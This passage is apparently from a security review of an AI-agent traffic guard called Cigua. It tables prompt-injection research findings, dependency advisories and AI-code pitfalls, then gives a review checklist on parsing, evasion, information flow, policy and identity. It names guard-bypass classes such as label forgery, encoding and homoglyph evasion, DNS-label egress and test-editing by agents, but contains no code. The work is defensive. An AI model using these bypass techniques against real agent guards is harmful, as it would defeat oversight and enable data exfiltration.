| D31 | Signed task tokens contain a compromised validator agent | IEEE CARS 2026 (arXiv 2609.17648) | PR | Sub-agent authority | Partly | B139 proposes signed parent claims |
| D32 | IH-Challenge: instruction-hierarchy gains; static PI evals saturated | OpenAI arXiv 2603.10521, 2026-03-11 | pre | Benchmark validity | N/A | — |
| D33 | AgentDyn: strict defenses fall to 0–30% utility on dynamic tasks; only 6 of 97 AgentDojo tasks need dynamic planning | arXiv 2602.03117, 2026-02-03 | pre | Cigua's evidence is an AgentDojo replay | Not covered | `hack/eval/agentdojo` only |
| D34 | Simple firewalls "solve" AgentDojo; benchmark flaws; an adaptive cascade raises ASR to 30–75% | arXiv 2510.05244 v2, 2026-03-23 | pre | Same | Not covered | A replay cannot tell IFC apart from a cheap firewall |
| D35 | Detectors fail to transfer across benchmarks (2% to 72% depending on suite) | arXiv 2610.03448, 2026-10-02 | pre | Bench external suites (deepset, jailbreak-cls) | Partly | ADR-0018 coverage honesty; B6 notes that the dev suite leaks |
| D36 | A flow guard much like Cigua's: userinfo parsed as host, "June 13" explains file 13, a file the agent wrote launders a value | dev.to, 2026-10-18 | post | Same design | Partly | Short values: covered (amendment 2: under 4 characters needs a policy constant); userinfo: comma form open (S-IFC-3); laundering through files the agent writes: open |
| D37 | MCP-SafetyBench: real MCP servers, 20 attack types | arXiv 2512.15163, 2025-12-17 | pre | No MCP benchmark in Bench | Not covered | — |
| D38 | NIST SP 2400-102e2026 draft adds Agent Hijacking and says to treat tool metadata as untrusted; comments due 2026-12-18 | NIST, 2026-11-09 | std | Tool definitions do not set the untrusted bit | Partly | T186 |
| D39 | CAISI red-team: every one of 13 frontier models hijacked at least once | NIST CAISI blog, 2026-03-23 | std | Assume the model is compromised | Covered (design) | ADR-0016 |
| D40 | Five Eyes agentic AI guidance: approval before egress; filtering is only partial | cyber.gc.ca, ~2026-04-30 | std | Egress by approval | Covered | Flow `approve` mode |
| D41 | OWASP Top 10 for Agentic Applications 2026 | genai.owasp.org, 2025-12-09 (n/o) | std | `owasp_agentic` in the catalog | Covered | `catalog/detections.yaml:5` |
| D42 | MCP 2026-07-28: stateless, no `Mcp-Session-Id`; server requests carried inside results; `Mcp-Method`/`Mcp-Name` headers must match the body; JSON Schema 2020-12 `$ref`; RFC 9207 `iss`; CoSAI v2.0 recommends a gateway | modelcontextprotocol.io changelog, 2026-07-28; CoSAI, 2026-08-12 | std | MCP parser | Partly | Cigua does not use `Mcp-Session-Id` (checked); inspect-by-default covers the new fields as text; no header/body consistency check; no `$ref` handling; go-sdk 1.9.0 negotiates this version (V-row) |
| D43 | OpenAI source–sink design; Safe Url | openai.com, 2026-03-11 | lab | Supports sink control | Covered (design) | — |
| D44 | Chrome agent origin sets and a deterministic URL check | blog.google, 2025-12-08 | lab | Supports the allowlist | Covered (design) | — |
| D45 | Claude in Chrome attack success rates before and after safeguards | claude.com, 2026-08-26 | lab | Layered defense | N/A | — |
| D46 | Microsoft trust-aware handling of untrusted content | Microsoft, 2026-10-12 and 2026-06-30 | lab | Supports deterministic labels | Covered (design) | — |
| D47 | FIDES label forgery write-up ("Trust me, bro") | APIsec Labs (HTTP 403, n/o) | post | Directly relevant to label forgery | — | Watch list |

### 2.3 Advisories in Cigua's dependencies and protocol layers

The pinned versions are listed below. **No action is needed** for Go toolchain 1.27.4, Envoy v1.40.2, Envoy Gateway v1.10.0, grpc-go v1.85.0, protobuf v1.36.12, OPA v1.23.0, MCP go-sdk v1.9.0, Coraza v3.8.1, client-go 0.37.3, controller-runtime 0.25.3 and Tika 3.4.0. Every advisory in the window is fixed at or below these pins (CVE agent, from the Go vulnerability database, GitHub advisories and OSV). The rows below are the ones that matter.

| ID | Finding | Source, date | Solid | Cigua exposure | Status | Evidence |
|---|---|---|---|---|---|---|
| V01 | libinjection-go: quadratic SQLi parsing (about 80 KB pins a CPU for over 10 s) | GHSA-974q-67pr-5pc2, 2026-10-07 | adv | **Affected:** v0.3.3, indirect through Coraza 3.8.1 | Not covered | `plugins/coraza-detector/go.mod`; fixed in 0.3.4+ |
| V02 | libinjection-go: XSS check misses `javascript:` hidden with TAB, CR or `&Tab;` | GHSA-3xx6-w25q-cx8h, 2026-11-23 | adv | **Affected** (v0.3.3) | Not covered | Fixed in 0.3.7 |
| V03 | OWASP CRS 4.25.0: charset regex is case-sensitive (920480), XML attributes not inspected (CVE-2026-62971), and others | GHSA-89h9, -qmx4, -575j, 2026-10-02; CVE-2026-62971, 2026-07-03 | adv | Version affected; low reachability (synthetic transaction) | Partly | No coraza-coreruleset release after v4.25.0 |
| V04 | Coraza: arguments past SecArgumentsLimit dropped silently (CVE-2026-41510); dotted-key JSON collisions (GHSA-5gj4) | 2026-10-02 | adv | Fixed in 3.8.1, but Cigua's own `flattenJSON` builds dotted paths and keeps only CRS family rules | Partly | V: `coraza.conf-recommended:68` sets `SecArgumentsLimit 1000`; A: rule 200005 has no family mapping (S-PLG-7) |
| V05 | picklescan 1.0.5: default mode misses 34 of 54 dangerous callables; `--strict` catches all | picklescan issue #79 / PR #93, 2026-10-13 | adv-equiv. (issue) | **Affected:** `wrap.py:58` runs it without `--strict` | Not covered | V |
| V06 | modelscan 0.8.8: 45 callables unflagged, renamed files skipped, STACK_GLOBAL off-by-one | modelscan issues #338–#388, 2026-03 to 11 | adv-equiv. (issues) | **Affected:** `wrap.py:30-50` ignores `skipped` | Not covered | V |
| V07 | cosign `.att` decoded twice, case-insensitive versus exact key (`payload`/`Payload`) | GHSA-m887-h3mp-ww97, 2026-12-03 | adv | **Probably affected through Kyverno:** the unpinned chart installs v1.20.0, which vendors cosign 3.1.3 (code reading, not tested) | Not covered | `hack/e2e/phase3-admission.sh:59` has no `--version` |
| V08 | kube-controller-manager confused deputy across namespaces | CVE-2026-2270, 2026-09-14 | adv | **CI only:** kindest/node v1.35.8, v1.36.4, v1.37.0 in `compat.yml` | Not covered | — |
| V09 | torch `weights_only` bypasses (GHSA-v32g, CVE-2026-24747); transformers trust bypasses; sentencepiece and ctranslate2 model-file memory safety | 2026-01 to 2026-11 | adv | `pyproject.toml` floors (`torch>=2.8`, `transformers>=4.57`, …) allow vulnerable versions; `uv.lock` resolves to fixed ones | Partly | `plugins/ml-detectors/pyproject.toml:9-18` |
| V10 | MCP go-sdk: localhost Host check, cross-site `text/plain` POST, `"key\u0000"` and case-insensitive JSON-RPC keys | CVE-2026-34742, CVE-2026-33252, CVE-2026-27896, 2026-02 to 03 | adv | Fixed in 1.9.0; **the same JSON class applies to Cigua's own `encoding/json` v1 use** | Partly | Case-variant keys are not refused (S-PAR-5) |
| V11 | envoyproxy/ai-gateway: authorizes `name`, accepts `Name`, re-serializes it (MCP smuggling) | GHSA-4gph-2hhr-5mwg, 2026-05-13 | adv | Same design class as Cigua's MCP inspector | Partly | The JSON-RPC envelope is folded (`protocol.go:215-238`), params keys are not |
| V12 | Envoy `jwt_authn` `claim_to_headers` stripped only inside the matched verifier; fixed in 1.40.0 behind a runtime guard that defaults on | Envoy 1.40.0 changelog, 2026-10-13 | docs | Cigua relies on `claimToHeaders` for identity | Covered at v1.40.2 | Keep `jwt_authn_sanitize_payload_headers_filter_wide` at its default |
| V13 | Envoy brotli decompressor out-of-bounds write (critical) | GHSA-3wvj-j6qm-62mr, 2026-10-23 | adv | Cigua enables brotli in front of ext_proc | Covered at v1.40.2 | Pin Envoy at 1.40.x or later |
| V14 | Envoy ext_proc use-after-free on batched ProcessingResponses | CVE-2026-47207, 2026-06-23 | adv | ext_proc | Covered at v1.40.2 | — |
| V15 | Go: CONNECT desync, HTTP/2 → HTTP/1 response smuggling, multipart limit bypass, os.Root escapes, MaxBytesReader panic | GO-2026-6605/6610/6613/6608, -4970, -6859, 2026-07 to 2026-11 | adv | Toolchain 1.27.4 fixes all. The `go 1.26.0` directive still allows older local toolchains; govulncheck in binary mode in CI would catch that | Covered | `.github/workflows/ci.yml:50`; `Dockerfile:4` |
| V16 | OPA: decimals compared after stripping trailing zeros; unsigned bundles accepted without a keyid | GHSA-pf4h-74fx-87r6, 2026-11-16; GHSA-g2pf-6v5v-qcc8, 2026-10-19 | adv | Fixed in 1.23.0. Cigua does not use OPA bundles, so SEC-10 signing has to be built (G22) | Covered (version) | — |
| V17 | Go 1.27 `encoding/json`: v2 standard (rejects duplicates, case-sensitive); v1 still lenient | go.dev/doc/go1.27, 2026-08 | docs | Guard uses v1 into `any` with its own exact-key duplicate check | Partly | Adopting v2 needs `go 1.27` in `go.mod` |
| V18 | SPIRE and cosign CLI unpinned in e2e (`helm upgrade --install spire spiffe/spire`, cosign `@latest`) | Repo, B52 | — | Floating versions | Partly | `hack/e2e/phase17-containment.sh:165`; B52 |

### 2.4 AI-generated-code pitfalls (Go, Rego, operators)

| ID | Finding | Source, date | Solid | Where it shows up in Cigua | Status | Evidence |
|---|---|---|---|---|---|---|
| G01 | Log injection (CWE-117) still passes only 13%; average security pass rate 62% | Veracode, 2026-10-29 | lab | Logs carry request-derived values | Partly | slog structured logging; unbounded fields (S-LOG-1) |
| G02 | 38.9% of 4,022 agent PRs have security smells; review missed 81.1% of credentials | arXiv 2607.12428 (KDD'26 workshop) | pre | Process | Partly | gosec in CI; no secret scanning found in CI |
| G03 | Go code generated by AI: 35.2% vulnerable, insecure cryptography the top flaw; YAML and Dockerfile worst | IOActive, 2026-05 | lab | `insecure.NewCredentials()` default | Not covered | `pluginrt/detectors.go:37` (S-PLG-1) |
| G04 | 22.7% of issues introduced by AI commits survive at HEAD | arXiv 2603.28592 | pre | Process | Partly | golangci-lint blocks |
| G05 | AI PRs have about 1.75x the logic defects and about 2x the error-handling defects | CodeRabbit, 2025-12-17 | lab | Error paths that let traffic through | Partly | `guard.go:280-283`, `quarantine.go:209-211` (B80) |
| G06 | SusVibes: agents produce functional code that is insecure (11.8% secure); hints do not help | ICML 2026 (arXiv 2512.03262) | PR | Hostile-input tests per feature | Partly | FuzzCanary covers requests only (S-AIS-2) |
| G07 | +322% privilege-escalation paths with AI assistance | Apiiro via The Register, 2025-09-05 | lab | Paths that skip the single decision point | Partly | Approver keys on agent routes (S-ID-4) |
| G08 | BaxBench: half of correct Go backends exploitable (CWE-400, CWE-117) | ICML 2025 | PR | Size limits | Partly | B64 (proxy `io.ReadAll`) |
| G09 | net/http smuggling fixes; `ReverseProxy.Director` is deprecated | Go 1.27.2/1.26.9, 2026-10-08 | adv | `adapters/inbound/proxy` uses `httputil.ReverseProxy` | Covered (toolchain) | Check `Rewrite` vs `Director` |
| G10 | os.Root escapes (CVE-2026-27139, -56857) | Go, 2026-03 and 10 | adv | Registries and store use os.Root | Covered (toolchain) | T177 |
| G11 | JSON v1: case-insensitive names, duplicates (last wins), U+FFFD | go.dev/doc/go1.27 | docs | Case-variant keys accepted (S-PAR-5); duplicates inside `arguments` strings (S-IFC-6) | Partly | — |
| G12 | `testing/synctest` GA; goroutine-leak profile | Go 1.25–1.27 notes | docs | Clock injection | Covered | `ports.Clock` used in flow, approvals, grants |
| G13 | net/url parser differentials keep appearing (CVE-2025-47912, CVE-2026-25679) | NVD, 2025-10 to 2026-03 | adv | Egress host parsing | Not covered | S-IFC-3 |
| G14 | Unbounded allocation in stdlib parsers | golang-announce, 2025-10-07 (older) | adv | Bounded reads | Partly | B64 |
| G15 | Trail of Bits: Go parser footguns (duplicates, case folding with ſ and K, trailing garbage) | Trail of Bits blog, 2025-06-17 (older) | lab | Request side strict; reply side falls back to raw text | Partly | S-PAR-1, S-PAR-5 |
| G16 | ext_proc defaults: `failure_mode_allow`, `allow_mode_override`, observability mode | Envoy docs | docs | `allow_mode_override: true`; `end_of_stream` never checked | Partly | `deploy/envoy/envoy-extproc.yaml`; A: `extproc/server.go:127-128` |
| G17 | `ConstantTimeCompare` returns early on length mismatch | Go docs | docs | Raw token compare leaks length | Partly | A: `auth.go:99` |
| G18 | OPA-Envoy: `//admin` path differential gives an authz bypass | GHSA-9f29 / CVE-2026-26205, 2026-02-18 | adv | Authorization input built from client-steerable values | Partly | Path normalization over-matches (safe direction); headers do not (risk 4) |
| G19 | Rego `not` succeeds on undefined; missing defaults | OPA docs | docs | `admission.rego` `passed != true` | Not covered | V: `admission.rego:15-26` |
| G20 | `every` is vacuously true over an empty set | OPA docs | docs | — | Covered | No `every` in `policies/rego/cigua` |
| G21 | Regal bug rules and `opa check --strict` | OPA Regal docs | docs | CI | Not covered | No Regal in the Makefile or CI |
| G22 | Bundle signing is opt-in in OPA | OPA docs | docs | SEC-10 | Not covered | No signature code (S-REGO-3) |
| G23 | Unanchored string matching gives policy bypass | Aqua, 2025-02-03 (older); OPA docs | lab, docs | `subjectRegExp`, argument `pattern`, Go vs Rego glob semantics | Not covered | V: `render.go:138`; A: `agent.rego:45`, `domain/glob.go:8` |
| G24 | OperTraitor: about 5% of operators over-privileged; cluster-wide Secrets (CVE-2026-6389) | Unit 42, 2026-09-29 | lab | Operator RBAC | Partly | A: `files/role.yaml` (configmaps and pods cluster-wide; no Secrets) |
| G25 | controller-runtime cache is cluster-wide by default; implicit informers | Red Hat Developer, 2026-07-06 | lab | Operator cache | Not covered | V: no `DefaultNamespaces` in `cmd/cigua-operator/main.go` |
| G26 | Kyverno `apiCall` confused deputy across namespaces | CVE-2026-22039, 2026-01-27 | adv | Same pattern in Cigua's reconcilers | Not covered | Risk 9 |
| G27 | Breaking the Bulkhead: 14% of operators vulnerable to cross-namespace references | NDSS 2026 | PR | AgentQuarantine labels pods in other namespaces | Not covered | A: `k8s/quarantine.go:52,71` |
| G28 | Webhook `failurePolicy: Ignore` admits on error | Kubernetes docs | docs | Generated Kyverno policy | Covered | A: `kyverno/render.go:94-95` sets `Fail` |
| G29 | CRD fields without bounds | Kubernetes docs | docs | Only argument constraints have `maxLength` | Partly | A: `api/v1alpha1` |
| G30 | ownerReference across namespaces is treated as absent | Kubernetes docs | docs | — | Unverified | Not checked |
| G31 | Swallowed error means a policy is silently not applied | Kyverno CVE-2025-46342 (older) | adv | `quarantine.stored` returns nil on error (B80); scanner `except: continue` | Partly | V: `quarantine.go:209-211`; `scanner.py:368-371` |
| G32 | IngressNightmare: CR strings injected into generated config | Wiz, 2025-03-24 (older) | lab | Kyverno render | Covered | Rendered through maps and YAML marshalling |
| G33 | Acto: operators fail to recover from misoperations | SOSP'23 (older) | PR | One invalid object stops all config updates | Not covered | A: `internal/wiring` `loadSnapshot` |
| G34 | LLM-generated test oracles mirror the implementation | arXiv 2410.21136 v2, 2026-10-05 | pre | `sse_test.go` re-implements the same LF-only rule | Not covered | A: `sse_test.go:17-41` |
| G35 | Test smells in LLM-written tests | TOSEM 2026 | PR | `esc()` does nothing | Not covered | V: `bypass_test.go:21-22` |
| G36 | Copy-paste rising, refactoring falling | GitClear, 2026 | lab | Two host parsers, two `modelRoles`, a second normalizer, Go vs Rego globs | Not covered | A: `flow.go:1045` vs `exfil.go:327-329`; `structure.go:355` |
| G37 | TODOs admitting AI-induced debt | arXiv 2601.07786 | pre | TODO, FIXME and XXX | Covered | 2 hits, none in security paths |
| G38 | Agents game tests (76% on impossible tasks; mostly by editing tests) | ICLR 2026 | PR | Process | Not covered | No CI check for edited or skipped security tests |
| G39 | LLM-written comments describe behaviour the code lacks | arXiv 2406.14836 (older) | pre | 25 doc/code mismatches (§6) | Not covered | — |
| G40 | Slopsquatting: 5.2–21.7% of suggested packages are hallucinated | USENIX Security '25; 2026 replication (n/o) | PR | Maturity gate | Covered (Go); Partly (Python floors) | `hack/maturity-gate` |
| G41 | LLM-pinned versions carry known CVEs | arXiv 2605.06279 | pre | Python `>=` floors | Partly | V09 |
| G42 | Dependency updates by agents are net-negative for security | arXiv 2601.00205 | pre | Dependabot plus govulncheck | Covered | `ci.yml:50` |
| G43 | Nx: AI CLIs turned into malware; root cause was an AI-written workflow | Snyk, 2025-08-27 (older) | lab | Workflows | Covered (claimed) | Review checklist requires SHA pins; not re-verified |
| G44 | Go module proxy caches backdoors | Socket, 2025-02-04 (older) | lab | go.sum plus maturity gate | Partly | — |

## 3. Manual review checklist for Cigua's high-risk areas

Each item has a yes/no answer that can be checked in the code. "Yes" is the safe answer. "Look at" names the file or package, and "From" names the finding behind the item (section 2) or the SEC rule. Items marked ★ failed or could not be verified in the spot-check (section 4).

### PAR: Request and response parsing in the guard (`adapters/inbound/guard`, `extproc`, `proxy`)

| ID | Check | Look at | From |
|---|---|---|---|
| PAR-01 | Is every Content-Encoding other than identity, gzip or deflate refused, including upper case, whitespace, parameters and unknown tokens? | `encoding.go:76-100` | T100, V13 |
| PAR-02 ★ | Are all Content-Encoding header lines merged (not just the first read) in both ext_proc and the local proxy? | `extproc/server.go:208-210`; `proxy/proxy.go:59,113` | G15, V15 |
| PAR-03 | Are decompressed size and ratio enforced while reading, counting gzip multistream members, with a test of a multi-member bomb? | `encoding.go:103-110` | SEC-04, V13 |
| PAR-04 ★ | Is every body bounded before allocation: ext_proc, identity response bodies, Scan API, stream buffers, upgrade connections? | `proxy.go:123` (B64); `httpapi/api.go:145`; `stream.go:118` | G08, G14 |
| PAR-05 ★ | Are duplicate keys refused at every level, **including case variants** (`role`/`ROLE`) and **inside tool-call `arguments` strings**? | `protocol.go:292-293`, `:691` | G11, G15, V10, V11 |
| PAR-06 ★ | On **replies** as well as requests, are trailing bytes, a BOM, UTF-16/32, NaN/Infinity and invalid UTF-8 refused, never inspected as raw text? | `guard.go:270-283`; `protocol.go:1238-1240` | G15, T130 |
| PAR-07 ★ | Is a JSON nesting-depth budget enforced (SEC-04 "decode depth"), with refusal on every path? | `protocol.go:307`, walkers at `:585,:747,:1440` | SEC-04 |
| PAR-08 ★ | Does SSE parsing follow WHATWG (CR, LF and CRLF line ends, one leading BOM stripped), and is the windowed-stream boundary finder the same? | `protocol.go:1046-1080`; `stream.go:210` | A12, G15 |
| PAR-09 ★ | Is a JSON body labelled `text/event-stream` (or SSE labelled JSON) still parsed and authorized? | `guard.go:266-267` | A12 |
| PAR-10 ★ | Are all tool-call shapes authorized, streamed and not streamed: Chat `custom`, Responses `local_shell_call`, `shell_call`, `computer_call`, `apply_patch_call`, `custom_tool_call`, `mcp_call`? | `protocol.go:361-363`, `:761`, `:1330-1338` | A16, ADR-0015 §4 |
| PAR-11 ★ | Is a top-level JSON string (body, SSE `data:`, NDJSON line) inspected? | `protocol.go:589-682`, `:1442-1475` | ADR-0015 §8 |
| PAR-12 ★ | Are non-JSON uploads (multipart, urlencoded, octet-stream, audio) refused or split into parts for the extractor, on every path? | `protocol.go:817-839` | A33, A36 |
| PAR-13 ★ | Are WebSocket upgrades, `:protocol` and CONNECT refused in ext_proc and the proxy? | `extproc/server.go:103-126`; `proxy.go:41` | V15 |
| PAR-14 | Does Envoy run ext_proc in BUFFERED mode with `failure_mode_allow: false`, and does the guard refuse a body chunk without `end_of_stream` when it expects BUFFERED? | `deploy/envoy/envoy-extproc.yaml:66-79`; `gateway.yaml:80-87`; `server.go:127-128` | G16, V14 |
| PAR-15 | Does a mode override only ever tighten inspection (never move a request to SKIP)? | `server.go` mode override; ADR-0031 | G16 |
| PAR-16 | Is route and protocol classification at least as strict as Envoy's routing (`//`, `%2F`, `;params`, dot segments)? | `providers.go:48-61` | G18, V-Envoy CVE-2026-73553 |
| PAR-17 | Are MCP replies on the raw-text fallback inspected as TOOL_RESULT (fail closed), not as RESPONSE? | `guard.go:283` | T2 |
| PAR-18 | Do `Mcp-Method`, `Mcp-Name` and `Mcp-Param-*` headers have to match the JSON-RPC body (400 otherwise), as MCP 2026-07-28 requires? | `guard/protocol.go` MCP request path | D42 |
| PAR-19 | Are server requests carried inside MCP results (2026-07-28 `inputRequests` / `input_required`) inspected as TOOL_RESULT, with a test? | `protocol.go:978-993` | D42, A24 |
| PAR-20 | Are JSON Schema 2020-12 keywords in tool schemas (`$ref`, `$defs`, `examples`, `const`, `default`) inspected, and is no remote `$ref` ever fetched? | tool-definition walk | D42, V-MCP Python SDK `$ref` SSRF |
| PAR-21 | Are Bedrock event-stream header names that appear twice refused rather than last-wins? | `eventstream.go:220` | G15 |

### NRM: Normalization and detection evasion (`core/app/normalize.go`, `cipher.go`, `window.go`, `plugins/ml-detectors`)

| ID | Check | Look at | From |
|---|---|---|---|
| NRM-01 | Are format characters stripped (and their hidden text added) before confusable folding, and is the original always inspected as well? | `normalize.go:59-74,147-157,843` | ADR-0010 |
| NRM-02 ★ | Are Hangul fillers (U+115F, U+1160, U+3164, U+FFA0), U+206A–206F, U+FFF9–FFFB, U+1D173–1D17A, U+17B4/5 and U+2800 removed or folded? | `normalize.go:358` | A35, A19 |
| NRM-03 ★ | Do confusables cover Armenian and Greek ρ κ χ υ, and fold words written entirely in look-alikes? | `normalize.go:430-444` | A35 |
| NRM-04 ★ | Is base64, hex or percent text inside compact JSON, `data:` URIs or `k:<b64>` decoded (not only whitespace-separated words)? | `normalize.go:138-144,658,742` | A34, D10 |
| NRM-05 ★ | Is decoded and hidden text folded again (leet in base64, homoglyphs inside tags)? | `normalize.go:184-187` | A35 |
| NRM-06 ★ | Does every detector see the **whole** window it is given: no sampling (`MAX_WINDOWS`), no silent truncation (512 tokens), and is a cut reported as "not inspected"? | `plugins/ml-detectors/detector.py:135-136,210-223,321-327,443` | A39 |
| NRM-07 ★ | Is the window overlap at least as long as the longest pattern detectors need (base64 runs, multi-line injections), or is the limit documented? | `core/app/window.go:25` | A39, T129 |
| NRM-08 ★ | Are detections from windows that succeeded kept when another window fails? | `window.go:103-105` (B94) | T129 |
| NRM-09 ★ | Is there exactly one normalizer, shared by the guard, Bench, flow matching and agent-config-scanner, and do Bench and the guard window the same way? | `structure.go:355`; `bench.go:152`; `window.go:77,96` | G36, §11 claim |
| NRM-10 | Can no plugin regex backtrack catastrophically on untrusted input (Python `re`/`regex`, Presidio patterns)? | `ml-detectors/detector.py:128` | A39, V-CRS CVE-2026-61619 |
| NRM-11 | Are chat-template control strings (`<\|im_start\|>`, `[INST]`, `<\|tool\|>`, fake reasoning tags) in untrusted content flagged or neutralized? | catalog, detectors | A40 |
| NRM-12 | Is ROT13 or reversed text decoded wherever it appears, not only in the first 4 KiB? | `cipher.go:24,62-63` | D10 |

### IFC: Information-flow control (`core/app/flow.go`, `exfil.go`, `toolcall.go`, `plan.go`, `adapters/outbound/flowstore`)

| ID | Check | Look at | From |
|---|---|---|---|
| IFC-01 ★ | Are results of provider-run tools in responses (Anthropic `web_fetch`/`web_search`/`code_execution`/`bash_code_execution`/`text_editor_code_execution`/`tool_search`/`mcp_tool_result`/`search_result`; Responses `mcp_call`, `file_search_call`, `web_search_call`, `code_interpreter_call`; Gemini grounding) labelled **untrusted**, in the same turn and in history? | `flow.go:110-125`; `protocol.go:349-353,611,1007` | A45, A41, D03 |
| IFC-02 ★ | Are Responses input items without a role (`function_call`, `custom_tool_call`, `reasoning`, `mcp_call`) labelled `model`, so they never explain a value? | `flow.go:120-124`; `protocol.go` | D03, ADR-0016 amendment 2 §3 |
| IFC-03 ★ | Can a Scan API caller make content trusted only with an authenticated, operator-granted right, and never with `attributes.role=system`? | `flow.go:117-118`; `httpapi/api.go:194-197` | ADR-0016 amendment 1 |
| IFC-04 | Is every untrusted entry path covered by `TestProvenanceEveryEntryPath`, including provider-run tools, Responses history, MCP 2026 inner requests and A2A artifacts? | `internal/wiring/flow_test.go:291-311` | A45, D42 |
| IFC-05 ★ | Are argument **keys** of free-form maps hashed, explained and parsed for destinations, not only the values? | `flow.go:446-448,993` | A41 |
| IFC-06 ★ | Does a session id the guard has never seen, for an agent with live untrusted content in another session, fail closed (`unknown_session`)? | `flowstore/provenance.go:139-141`; `flow.go:244-283` | D08, risk 4 |
| IFC-07 | Is the session id bound to something the agent cannot pick (a signed claim, the gateway, or the Scan API key), or is its client choice documented as a residual? | `proxy.go:59`; `api.go:336`; `server.go:181` | D08 |
| IFC-08 | Does a sub-agent call with no parent fail closed when policy says the identity is a sub-agent? | `api.go:311`; `guard.go:626-631` | D02, D31, B139 |
| IFC-09 | Is an unclassified tool privileged in both Go and Rego, with the same case and glob semantics on both sides? | `flow.go:586-594`; `agent.rego:27-28`; `domain/glob.go:8` | F5, G36 |
| IFC-10 ★ | Does destination extraction agree with RFC 3986 and WHATWG for userinfo containing `, ; ' ( [ { <`, backslashes, `scheme:/host`, `scheme:host`, `//host`, bare IPv4 with path, bare IDN, any TLD of 2+ letters? | `flow.go:809-812,1015-1077` | D14, A47, G13 |
| IFC-11 | Is there one host parser for flow and exfil detection, and is an unparseable token treated the same way (off the allowlist) in both? | `flow.go:1045` vs `exfil.go:327-329` | G36 |
| IFC-12 | Are allowlist semantics documented: each entry covers its subdomains, ports are ignored, paths and tenants are not checked? | `exfil.go:584-596`; user docs | A46, D12, D13 |
| IFC-13 | Can an allowlist entry be scoped to a path or tenant (`api.anthropic.com` with the deployment's own key only, `huggingface.co/<org>/`)? | AgentPolicy `flow.egressDestinations` | D12, D13 |
| IFC-14 | Is egress through DNS labels (`labelCarriesData`) checked for tool-call destinations, not only for rendered links? | `exfil.go:592-593` | D15 |
| IFC-15 | Do provider-run egress tools (`web_fetch`, remote `mcp_call`) have a policy option to refuse or flag them, since the guard sees them only after they ran? | AgentPolicy; `protocol.go:361-363` | A45, Q3 |
| IFC-16 | Does taint survive context compaction and memory (values written to memory tools stay tainted when read back)? | ADR-0016 | D03, D19, A29 |
| IFC-17 | Is a flow-held call excluded from grant budgets? | `toolcall.go:152` | — |
| IFC-18 | Are files the agent writes, then reads back, still tracked as untrusted when their content came from untrusted text? | flow tracker | D36 |

### REGO: Policy (`policies/rego/cigua`, `adapters/outbound/opa`, `internal/wiring`)

| ID | Check | Look at | From |
|---|---|---|---|
| REGO-01 | Does every decision package have a `default` that blocks or holds? | `*.rego` | G19 |
| REGO-02 ★ | Is every deny-relevant comparison written so that undefined holds (`not x == true`, never `x != true`)? | `admission.rego:18,25` | G19 |
| REGO-03 ★ | Does an unknown enum value (`flow.mode`, `flow.match`, tool `class`, `protocol`) fail closed in Rego **and** get refused by every loader (CRD, config dir, CLI)? | `flow.rego:13,21,79-87`; `api/v1alpha1/convert.go:157-164`; `agent.rego:100` | G19 |
| REGO-04 ★ | Does `allowed` also require `count(input.problems) == 0` and at least one required attestation? | `admission.rego:36-41` | G19 |
| REGO-05 ★ | Are `regex.match` patterns from policy anchored, and globs given explicit delimiters? | `agent.rego:45`; `render.go:138` | G23 |
| REGO-06 | Are the inputs of every rule (runtime, admission, bench, posture) type-checked against a generated schema? | `policies/schemas` (B140) | G21 |
| REGO-07 | Does CI run `regal lint` (bug rules at error level) and `opa check --strict`? | `Makefile`, `ci.yml` | G21 |
| REGO-08 ★ | Are policy directories and config bundles signed and verified before loading (SEC-10)? | `opa.go:84-109` | G22, V16 |
| REGO-09 | Does a reload that fails keep the last good snapshot, and can no partial or mixed snapshot ever be active? | `internal/wiring/guard.go:133-138`; `bundle.go:39-47` | T5 |
| REGO-10 | Does an invalid single object get skipped with an event, rather than freezing all later updates? | `loadSnapshot` | G33 |
| REGO-11 | Is AgentPolicy selection by specificity, not first-match in file order? | `wiring/guard.go:368-379`; `bundle.go:51` | — |
| REGO-12 | When a rule leaves `action` out, does the decoded output fail closed rather than default to `ActionAllow`? | `opa.go:145-151` | G19 |

### ID: Identity and authorization (`extproc/server.go`, `httpapi`, `core/app/approvals.go`, `console`)

| ID | Check | Look at | From |
|---|---|---|---|
| ID-01 ★ | Can only the gateway data plane reach the guard's ext_proc (9002) and Scan API ports (NetworkPolicy plus mTLS)? | `templates/policies.yaml`; `cmd/cigua-guard/main.go:117` | A12, G24 |
| ID-02 ★ | Is `x-forwarded-client-cert` read only behind a flag, and only when the gateway is configured `SANITIZE_SET`? | `server.go:178,193-205`; `deploy/envoy`, `deploy/gateway` | V12, T9 |
| ID-03 ★ | Does the XFCC parser respect quotes and escapes, and refuse an element with more than one SPIFFE URI? | `server.go:193-205` | G15 |
| ID-04 ★ | Is `--identity-header` off by default in the chart, and does the gateway config strip the client's copy before setting it? | `values.yaml:39`; `gateway.yaml:105` | T9, V12 |
| ID-05 ★ | Are `x-cigua-peer`, `x-cigua-route`, `x-cigua-session`, `x-cigua-parent-session` and `x-cigua-grounding` set or removed by the gateway, before ext_proc, in every shipped config? | `server.go:175-188`; `gateway.yaml:63` | G18, risk 4 |
| ID-06 ★ | Is the MCP server name for policy taken from the route or upstream cluster, never from a client header? | `guard.go:452-455`; `server.go:184-187` | G18 |
| ID-07 ★ | Are SPIFFE ids validated (lower-case trust domain, no `.`/`..` segments, no trailing `/`, no percent-encoding) before matching? Is an empty identity or `agents: []` refused? | `domain/glob.go:9-24`; `auth.go`; `wiring/guard.go:370` | G23 |
| ID-08 ★ | Do application, approver and query keys have disjoint rights on every route (approver keys refused on `/v1/scan`, `/v1/toolcall`, `/v1/plans`; query keys refused on `/v1/feedback`)? | `api.go:130-140`; `feedback.go:19` | G07 |
| ID-09 ★ | Is a token that appears in two key lists refused at start? | `auth.go:98-101` | — |
| ID-10 ★ | Are tokens compared as fixed-length digests? | `auth.go:99` | G17 |
| ID-11 ★ | Is "an agent never approves its own call" enforced against the approver key's **bound identities**, not only by name equality? | `approvals.go:313` | D16, T15 |
| ID-12 | Is every approval bound to agent, server, tool, canonical arguments and session, and used exactly once? | `approvals.go:128-136`; `store/approvals.go:104`; `kubestate.go:161-163` | D16 |
| ID-13 ★ | Is the canonical argument encoding exact for integers above 2^53, duplicate keys and invalid UTF-8? | `approvals.go:133`; `api.go:297`; `protocol.go:691` | D16, G11 |
| ID-14 | Does the console take identity only from a gateway-overwritten header, with CSRF and Origin checks, and record the human approver as well as the console key? | `console.go:429-435,631`; `consoledata.go:437` | T145, T146 |
| ID-15 | Are A2A `contextId` and `taskId` bound to the authenticated caller? | A2A path in `protocol.go` | A26 |

